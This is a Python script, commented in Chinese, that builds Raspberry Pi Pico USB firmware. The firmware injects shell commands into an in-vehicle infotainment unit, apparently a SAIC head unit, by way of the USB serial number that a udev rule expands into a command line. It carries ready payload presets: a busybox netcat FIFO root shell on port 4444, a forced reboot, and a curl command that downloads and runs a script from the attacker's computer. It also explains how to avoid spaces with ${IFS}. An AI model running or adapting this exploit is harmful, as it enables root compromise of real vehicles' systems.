#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
build_inject.py --- 生成 Pico 注入固件（在 mgrec.uf2 的载荷槽里写入指定载荷）

原理：
  基础固件 mgrec.uf2 把 USB 序列号（iSerial）当成"注入载荷"发送。
  序列号字符串存放在固件偏移 0x10003C80，长度上限 115 字节。
  把这段字节替换成我们的 payload，重新打包成 .uf2 即可。

用法：
  python build_inject.py "payload字符串" 输出文件名.uf2
  python build_inject.py --preset 4444 输出.uf2        # 使用内置 4444 shell 载荷
  python build_inject.py --preset reboot 输出.uf2      # 使用 ;reboot;# 验证通道

约束（非常重要，违反会失败）：
  1. 载荷里不能有空格 —— 必须用 ${IFS} 代替
     原因：udev 把 ID_SERIAL_SHORT 拼进 RUN+ 命令行后会按空格切分参数
  2. 载荷长度 <= 115 字节
  3. 通常以 ";" 开头（跳出 serial: 参数），以 ";#" 结尾（注释掉后面的 dev_path:...）
"""

import argparse
import os
import struct
import sys

# ---- 基础固件与槽位 ----
DEFAULT_BASE = os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "firmware", "mgrec.uf2")
SLOT_OFFSET = 0x10003C80
SLOT_MAX = 115
MAGIC = b"\x55\x46\x32\x0A\x57\x51\x5D\x9E"   # UF2 magic
ORIGINAL = (b";busctl call com.saic.ivi.System /com/saic/ivi/System/Power "
            b"com.saic.ivi.System.Power SaveRebootReason i 3;reboot;#")

# ---- 内置载荷 ----
PRESETS = {
    # 在 4444 端口开一次性 root shell（FIFO 反向 shell，不依赖 nc -e）
    "4444": (b";mkfifo${IFS}/tmp/f;cat${IFS}/tmp/f|sh|/bin/busybox"
             b"${IFS}nc${IFS}-l${IFS}-p${IFS}4444>/tmp/f;#"),
    # 同上，但先清理旧 fifo（多次插拔更稳）
    "4444clean": (b";rm${IFS}-f${IFS}/tmp/f;mkfifo${IFS}/tmp/f;cat${IFS}/tmp/f|sh|"
                  b"/bin/busybox${IFS}nc${IFS}-lp4444>/tmp/f;#"),
    # 只用 ;reboot;# 验证注入通道是否有效（车机会重启）
    "reboot": b";reboot;#",
    # 让车机从我们电脑下载 x.sh 并执行（需要车机能访问电脑）
    # 注意：curl 会取自己的默认网关当目标
    "curl": (b';sh -c "set -- \\$(ip route);curl -so /data/x '
             b'http://\\${3:-192.168.137.1}:8000/x.sh;sh /data/x";#'),
}


def load_base(path):
    with open(path, "rb") as f:
        return bytearray(f.read())


def find_slot(data):
    """在 UF2 中找到覆盖 SLOT_OFFSET 的那一块，返回该块内偏移"""
    for i in range(0, len(data), 512):
        blk = data[i:i + 512]
        if blk[:8] != MAGIC:
            continue
        addr = struct.unpack("<I", blk[12:16])[0]
        size = struct.unpack("<I", blk[16:20])[0]
        if addr <= SLOT_OFFSET < addr + size:
            return i + 32 + (SLOT_OFFSET - addr)
    return None


def build(payload: bytes, out_path: str, base_path: str):
    if isinstance(payload, str):
        payload = payload.encode("ascii")

    if len(payload) > SLOT_MAX:
        sys.exit("[!] 载荷太长: %d > %d" % (len(payload), SLOT_MAX))
    if b" " in payload:
        sys.exit("[!] 载荷包含空格，必须用 ${IFS} 代替")

    data = load_base(base_path)
    off = find_slot(data)
    if off is None:
        sys.exit("[!] 在基础固件里找不到载荷槽位 0x%08X" % SLOT_OFFSET)

    # 校验原内容（防止基础固件不对）
    cur = bytes(data[off:off + SLOT_MAX])
    if cur != ORIGINAL:
        print("[!] 警告：槽位原内容与预期不同，继续覆盖")

    data[off:off + SLOT_MAX] = payload + b"\x00" * (SLOT_MAX - len(payload))

    with open(out_path, "wb") as f:
        f.write(bytes(data))

    print("[+] 已生成: %s" % out_path)
    print("    载荷长度: %d / %d" % (len(payload), SLOT_MAX))
    print("    载荷内容: %s" % payload.decode("ascii", "replace"))
    return out_path


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("payload", nargs="?", help="载荷字符串（不能含空格）")
    ap.add_argument("out", nargs="?", help="输出的 .uf2 文件名")
    ap.add_argument("--preset", choices=sorted(PRESETS.keys()),
                    help="使用内置载荷")
    ap.add_argument("--base", default=DEFAULT_BASE, help="基础固件路径")
    args = ap.parse_args()

    if args.preset:
        # 用 --preset 时只给一个位置参数，argparse 会填到 payload，这里纠正为输出文件名
        out = args.out or args.payload
        if not out:
            sys.exit("用法: build_inject.py --preset %s 输出.uf2" % args.preset)
        build(PRESETS[args.preset], out, args.base)
    else:
        if not args.payload or not args.out:
            ap.print_help()
            sys.exit(1)
        build(args.payload, args.out, args.base)


if __name__ == "__main__":
    main()
